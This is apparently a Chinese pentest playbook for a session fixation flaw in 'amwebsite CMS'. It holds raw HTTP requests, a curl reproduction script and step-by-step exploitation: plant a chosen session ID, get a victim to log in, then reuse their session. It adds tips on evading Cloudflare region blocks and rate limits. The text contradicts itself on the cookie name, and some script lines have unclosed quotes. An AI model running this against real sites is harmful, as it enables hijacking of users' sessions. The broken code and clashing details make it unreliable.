# amwebsite CMS：CMS_Session_ID 客户端自选 id 被原样采纳 → 会话固定（Session Fixation）

## 0. 原理与判据
PHP 默认 `session.use_strict_mode=0`：客户端提交的会话 id 只要字符合法（`a-z A-Z 0-9 , -`），
`session_start` 就直接采用它，不会丢弃并重新生成 → 攻击者可预先确定会话 id（固定原语）。

amwebsite CMS 的会话 id 走**非标准 Cookie 名 `CMS_Session_ID`**，在 `core/framework/core/base.php:88`
（约）调 `session_start`。本判据只看一件事：**给自选 id，服务端是否回写一个新 id**。

| 现象 | 结论 |
|-|-|
| 自选 id → 连续多次响应无 `set-cookie` | strict_mode=OFF，采纳自选 id ⇒ 固定成立 |
| 自选 id → 每次响应 `set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
| 自选 id 带 `.`/`_` → `Warning: session id ... illegal characters` | 未做白名单，直接进 `session_start`（顺带泄露 docroot） |

## 1. 前置条件
- 站点可达。该站族常挂 Cloudflare，**非允许地区/ASN 出口直接 403 `Attention Required`**，必须先换出口，
 否则 403 会被误读成"不支持"。
- 无需账号。
- Cookie 名 = `CMS_Session_ID`（写 `PHPSESSID` 等同没带，服务端会正常下发新 id，从而造成假阴性）。

## 2. 三步验证（实测形态）

### 2.1 基线：确认会话机制正常下发 id
```
GET / HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36
(不带 Cookie)
```
实测：`HTTP/2 200`，260017B，响应头
```
set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
⇒ 服务端会为新访客生成会话，会话机制活着（不是全静态）。

### 2.2 核心判据：自选合法 id，连打 5 次看 set-cookie
```
GET / HTTP/2
Host: <TARGET>
User-Agent: <同上>
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
实测：连发 5 次，**5/5 均 200 / 260017B，且 `set-cookie` 头一次都没出现**（`setcookie:[]` 空）。
⇒ 服务端采纳客户端自选 id 且不重生成 ⇒ `session.use_strict_mode=OFF`，会话固定原语成立。

证伪条件：若对自选合法 id 的响应稳定出现指向新随机值的 `set-cookie`（PHP 丢弃自选 id 重新生成），
则 strict_mode 为开启、固定不成立。**实测 5/5 反例为零。**

### 2.3 旁证：非法字符直接进 session_start（说明没有白名单过滤）
```
GET / HTTP/2
Host: <TARGET>
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
实测：`200 / 260453B`（比基线大，因为插了错误页），正文首部：
```
<b>Warning</b>: session_start: The session id is too long or contains illegal characters,
valid characters are a-z, A-Z, 0-9 and '-,' in <b>/www/wwwroot/site/ on line <b>88</b>
<b>Warning</b>: session_start: Failed to read session data: files
(path: /www/wwwroot/site/) in ... base.php on line 88
```
300 个 `A` 的超长 id（`CMS_Session_ID=AAAA...`）同样触发上述两条 Warning ⇒ 非法 id 未被丢弃，
而是直接进 `session_start`。**注意**：路径/行号泄露本身是另一个独立结论（display_errors=On），
本条只把它当"过滤缺失"的旁证；要拿绝对路径请走 display_errors 那条。

## 3. 复现脚本
```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
SID="fixtest$(date +%s)"

echo "=== 基线（应看到 set-cookie 新 id）"
curl -s --http2 -D - -o /dev/null "$T/" -H "User-Agent: $UA" | grep -i '^set-cookie' || echo "基线无set-cookie(异常:可能CF拦截/非amwebsite)"

echo "=== 自选id 5 次（全部 no-set-cookie 即成立）"
for i in 1 2 3 4 5; do
 out=$(curl -s --http2 -D - -o /dev/null "$T/" -H "User-Agent: $UA" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 [ -z "$out" ] && echo "第$i 次: no-set-cookie" || echo "第$i 次: $out"
 sleep 3
done

echo "=== 过滤旁证（有 illegal characters 即无白名单）"
curl -s --http2 "$T/" -H "User-Agent: $UA" -H 'Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```

## 4. 成立后怎么打（利用侧）
1. **有登录面**（同一 amwebsite 代码库的其它实例，含登录/注册/找回密码）：
 - 选一个长随机、只用 `a-zA-Z0-9` 的固定串 SID（别带 `.`/`_`，会走 illegal 分支）。
 - 先让服务端把该 id 落到会话文件：任意一次 GET 带 `Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 - 让受害者在持有 SID 的上下文里完成登录（同域链接/页面自动请求均可）。
 - 攻击者持同一 `CMS_Session_ID=SID` 访问，即为受害者登录态。
2. **先测"登录动作是否 regenerate"**：登录前后各抓一次 `set-cookie`。若登录成功后 id 被换掉
 （`session_regenerate_id(true)`），本原语在该登录面失效 → 换注册/找回密码/后台登录/子站入口再测。
3. **无登录面**（纯展示型实例）：只当"同一代码库/同构"证据，不要硬凑危害。

## 5. 失败常见原因（按优先级排查）
1. 出口被 Cloudflare 地区/ASN 拦 → 403 `Attention Required` / 挑战页，换出口再来。
2. Cookie 名写错（`PHPSESSID`/`sessid`）→ 服务端不认，永远回写新 id，被误判成 strict_mode 开。
3. 中间 CDN/反代自己下发同名 Cookie 覆盖 → 用 `--resolve <host>:443:<源站IP>` 直测源站对照一次。
4. 目标确实开了 `use_strict_mode=1`，或登录处 regenerate → 固定不成立，如实记为 negative。
5. 请求过快被限流/风控 → 单线程、间隔 ≥3s。

## 6. 记录规范
- 成立时必存：基线响应头、自选 id 的 5 次响应头（含"无 set-cookie"证据）、登录前后 set-cookie 对比。
- 本原语只在"目标登录面不改写会话 id"时才有实际危害，报告里要写清这一步的实测结果，不要默认成立。
